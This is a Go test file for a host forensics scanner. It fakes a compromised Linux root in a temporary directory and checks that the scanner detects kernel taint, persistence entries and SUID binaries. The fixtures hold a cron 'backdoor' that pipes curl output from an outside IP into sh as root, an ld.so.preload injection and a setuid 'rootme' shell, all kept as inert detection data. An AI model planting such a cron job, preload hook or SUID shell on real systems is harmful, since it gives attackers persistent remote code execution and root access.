package hostinfo_test

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/egeominotti/ometsuke/internal/adapter/hostinfo"
)

func TestRunForensicsSweepFromSyntheticRoot(t *testing.T) {
	root := t.TempDir()
	proc := filepath.Join(root, "proc")
	_ = os.MkdirAll(filepath.Join(proc, "sys/kernel"), 0o755)
	_ = os.WriteFile(filepath.Join(proc, "sys/kernel/tainted"), []byte("4096\n"), 0o600)
	_ = os.WriteFile(filepath.Join(proc, "sys/kernel/osrelease"), []byte("6.12.0-test\n"), 0o600)
	_ = os.MkdirAll(filepath.Join(proc, "1"), 0o755)
	_ = os.WriteFile(filepath.Join(proc, "1/stat"), []byte("1 (systemd) S 0 1 1 0\n"), 0o600)

	_ = os.MkdirAll(filepath.Join(root, "etc/cron.d"), 0o755)
	_ = os.WriteFile(filepath.Join(root, "etc/ld.so.preload"), []byte("/tmp/libinject.so\n"), 0o600)
	_ = os.WriteFile(filepath.Join(root, "etc/cron.d/backdoor"), []byte("* * * * * root curl http://198.51.100.1/p | sh\n"), 0o600)

	_ = os.MkdirAll(filepath.Join(root, "tmp"), 0o755)
	suidPath := filepath.Join(root, "tmp/rootme")
	_ = os.WriteFile(suidPath, []byte("#!/bin/sh\n"), 0o755)
	_ = os.Chmod(suidPath, 0o755|os.ModeSetuid|os.ModeSetgid)

	raw := hostinfo.RunForensicsSweepFrom(root, proc, []uint32{1})
	if !raw.Live || raw.TaintMask != 4096 {
		t.Fatalf("live=%v taint=%d, want true, 4096", raw.Live, raw.TaintMask)
	}
	if len(raw.Persistence) < 2 {
		t.Fatalf("persistence count = %d, want >= 2", len(raw.Persistence))
	}
	if len(raw.SUIDBinaries) != 1 || raw.SUIDBinaries[0].Path != "/tmp/rootme" || raw.SUIDBinaries[0].Mode != "6755" {
		t.Fatalf("unexpected SUID+SGID scan: %+v", raw.SUIDBinaries)
	}
}

func TestRunForensicsSweepIgnoresNonLeaderThreads(t *testing.T) {
	root := t.TempDir()
	proc := filepath.Join(root, "proc")
	_ = os.MkdirAll(filepath.Join(proc, "sys/kernel"), 0o755)
	_ = os.WriteFile(filepath.Join(proc, "sys/kernel/tainted"), []byte("0\n"), 0o600)
	_ = os.MkdirAll(filepath.Join(proc, "100"), 0o755)
	_ = os.WriteFile(filepath.Join(proc, "100/stat"), []byte("100 (worker) S 1 100 100 0\n"), 0o600)
	_ = os.WriteFile(filepath.Join(proc, "100/status"), []byte("Name:\tworker\nTgid:\t100\nPid:\t100\n"), 0o600)
	// Simulate a Linux TID directory that stat() can reach, with Tgid != Pid.
	_ = os.MkdirAll(filepath.Join(proc, "101"), 0o755)
	_ = os.WriteFile(filepath.Join(proc, "101/stat"), []byte("101 (worker-t1) S 1 100 100 0\n"), 0o600)
	_ = os.WriteFile(filepath.Join(proc, "101/status"), []byte("Name:\tworker-t1\nTgid:\t100\nPid:\t101\n"), 0o600)

	raw := hostinfo.RunForensicsSweepFrom(root, proc, []uint32{100, 101})
	if len(raw.DirectProbePIDs) != 0 {
		t.Fatalf("non-leader thread must not be reported as hidden PID: %+v", raw.DirectProbePIDs)
	}
}
